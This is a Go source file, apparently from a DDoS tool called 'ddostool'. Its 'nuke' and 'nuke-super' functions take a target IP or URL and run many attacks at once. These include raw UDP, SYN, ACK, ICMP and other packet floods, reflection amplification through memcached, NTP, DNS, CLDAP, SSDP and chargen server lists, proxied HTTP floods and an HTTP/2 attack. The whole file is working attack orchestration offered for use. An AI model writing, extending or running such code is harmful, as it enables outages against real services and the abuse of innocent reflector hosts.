// Cr. Vanterion
package main

import (
	"context"
	"fmt"
	"net"
	"path/filepath"
	"strings"
	"sync"

	"ddostool/internal/amp"
	"ddostool/internal/flood"
	"ddostool/internal/origin"
	"ddostool/internal/preset"
	"ddostool/internal/raw"
	"ddostool/internal/stats"
	"ddostool/internal/util"
)

func isIPAddr(s string) bool { return net.ParseIP(s) != nil }

func bestAmpReflectors() (string, []string) {
	for _, v := range []string{"memcached", "ntp", "dns", "cldap", "ssdp", "chargen"} {
		lines := util.LoadLines(v + "_open.txt")
		if len(lines) > 0 {
			return v, lines
		}
	}
	return "", nil
}

func globReflectorFiles(vec string) []string {
	seen := map[string]struct{}{}
	var out []string
	for _, pat := range []string{vec + "_open.txt", vec + "_*.txt"} {
		matches, _ := filepath.Glob(pat)
		for _, f := range matches {
			if _, dup := seen[f]; !dup {
				seen[f] = struct{}{}
				out = append(out, f)
			}
		}
	}
	return out
}

func runNuke(ctx context.Context, target string, port, dur int, st *stats.Job) error {
	if isIPAddr(target) {
		return nukeIP(ctx, target, port, dur, st)
	}
	return nukeURL(ctx, target, port, dur, st)
}

func nukeIP(ctx context.Context, ip string, port, dur int, st *stats.Job) error {
	var wg sync.WaitGroup
	var mu sync.Mutex
	var errs []string
	fail := func(e error) {
		if e != nil {
			mu.Lock()
			errs = append(errs, e.Error())
			mu.Unlock()
		}
	}
	thr := preset.Current.Threads
	modes := []struct {
		name  string
		multi int
	}{
		{"udp", 1}, {"ack", 1}, {"tcpsyn", 1}, {"stomp", 2},
	}
	total := 0
	for _, m := range modes {
		wg.Add(1)
		total++
		mt := thr * m.multi
		go func(mode string, t int) {
			defer wg.Done()
			fail(raw.RunAttack(ctx, mode, ip, port, dur, t, st))
		}(m.name, mt)
	}
	vec, refl := bestAmpReflectors()
	if vec != "" {
		wg.Add(1)
		total++
		go func() {
			defer wg.Done()
			fail(amp.Run(ctx, vec, refl, ip, dur, thr, st))
		}()
	}
	fmt.Printf("  [nuke] IP %s:%d — %d attacks\n", ip, port, total)
	wg.Wait()
	if len(errs) > 0 {
		return fmt.Errorf("%d/%d failed: %s", len(errs), total, errs[0])
	}
	return nil
}

func nukeURL(ctx context.Context, target string, port, dur int, st *stats.Job) error {
	var wg sync.WaitGroup
	var mu sync.Mutex
	var errs []string
	fail := func(e error) {
		if e != nil {
			mu.Lock()
			errs = append(errs, e.Error())
			mu.Unlock()
		}
	}
	host := target
	if i := strings.IndexAny(host, ":/"); i >= 0 {
		host = host[:i]
	}
	url := target
	if !strings.HasPrefix(url, "http://") && !strings.HasPrefix(url, "https://") {
		scheme := "http"
		if port == 443 {
			scheme = "https"
		}
		url = fmt.Sprintf("%s://%s:%d/", scheme, host, port)
	}
	total := 0
	if proxies := util.LoadLines("proxy.txt"); len(proxies) > 0 {
		r := flood.NewRunner(url, proxies)
		if len(r.Proxies) > 0 {
			wg.Add(1)
			total++
			go func() { defer wg.Done(); fail(r.Run(ctx, st)) }()
		}
	}
	if port == 443 {
		wg.Add(1)
		total++
		go func() {
			defer wg.Done()
			fail(h2Run(ctx, host, "443", dur, st))
		}()
	}
	vec, _ := bestAmpReflectors()
	if vec != "" {
		wg.Add(1)
		total++
		go func() {
			defer wg.Done()
			fail(originRun(ctx, host, vec, vec+"_open.txt",
				dur, preset.Current.Threads, true, st))
		}()
	}
	if total == 0 {
		return fmt.Errorf("nothing to fire — need proxy.txt or *_open.txt reflectors")
	}
	fmt.Printf("  [nuke] URL %s — %d attacks\n", url, total)
	wg.Wait()
	if len(errs) > 0 {
		return fmt.Errorf("%d/%d failed: %s", len(errs), total, errs[0])
	}
	return nil
}

func runNukeSuper(ctx context.Context, target string, port, dur int, st *stats.Job) error {
	if isIPAddr(target) {
		return nukeSuperIP(ctx, target, port, dur, st)
	}
	return nukeSuperURL(ctx, target, port, dur, st)
}

func nukeSuperIP(ctx context.Context, ip string, port, dur int, st *stats.Job) error {
	var wg sync.WaitGroup
	var mu sync.Mutex
	var errs []string
	fail := func(e error) {
		if e != nil {
			mu.Lock()
			errs = append(errs, e.Error())
			mu.Unlock()
		}
	}
	thr := preset.Current.Threads
	rawModes := []string{"udp", "icmp", "ack", "stomp", "tcpsyn", "tcpsplit"}
	total := 0
	for _, m := range rawModes {
		wg.Add(1)
		total++
		mt := thr
		if m == "stomp" {
			mt *= 2
		}
		go func(mode string, t int) {
			defer wg.Done()
			fail(raw.RunAttack(ctx, mode, ip, port, dur, t, st))
		}(m, mt)
	}
	for _, vec := range []string{"memcached", "ntp", "dns", "cldap", "ssdp", "chargen"} {
		files := globReflectorFiles(vec)
		if len(files) == 0 {
			continue
		}
		wg.Add(1)
		total++
		go func(v string, fl []string) {
			defer wg.Done()
			fail(amp.RunPool(ctx, v, fl, ip, dur, thr, st))
		}(vec, files)
	}
	fmt.Printf("  [nuke-super] IP %s:%d — %d attacks\n", ip, port, total)
	wg.Wait()
	if len(errs) > 0 {
		return fmt.Errorf("%d/%d failed: %s", len(errs), total, errs[0])
	}
	return nil
}

func nukeSuperURL(ctx context.Context, target string, port, dur int, st *stats.Job) error {
	var wg sync.WaitGroup
	var mu sync.Mutex
	var errs []string
	fail := func(e error) {
		if e != nil {
			mu.Lock()
			errs = append(errs, e.Error())
			mu.Unlock()
		}
	}
	host := target
	if i := strings.IndexAny(host, ":/"); i >= 0 {
		host = host[:i]
	}
	url := target
	if !strings.HasPrefix(url, "http://") && !strings.HasPrefix(url, "https://") {
		scheme := "http"
		if port == 443 {
			scheme = "https"
		}
		url = fmt.Sprintf("%s://%s:%d/", scheme, host, port)
	}
	total := 0
	if proxies := util.LoadLines("proxy.txt"); len(proxies) > 0 {
		r := flood.NewRunner(url, proxies)
		if len(r.Proxies) > 0 {
			wg.Add(1)
			total++
			go func() { defer wg.Done(); fail(r.Run(ctx, st)) }()
		}
	}
	if port == 443 {
		wg.Add(1)
		total++
		go func() {
			defer wg.Done()
			fail(h2Run(ctx, host, "443", dur, st))
		}()
	}
	vec, _ := bestAmpReflectors()
	if vec != "" {
		wg.Add(1)
		total++
		go func() {
			defer wg.Done()
			fail(originRun(ctx, host, vec, vec+"_open.txt",
				dur, preset.Current.Threads, true, st))
		}()
	}
	if total == 0 {
		return fmt.Errorf("nothing to fire")
	}
	fmt.Printf("  [nuke-super] URL %s — %d attacks\n", url, total)
	wg.Wait()
	if len(errs) > 0 {
		return fmt.Errorf("%d/%d failed: %s", len(errs), total, errs[0])
	}
	return nil
}
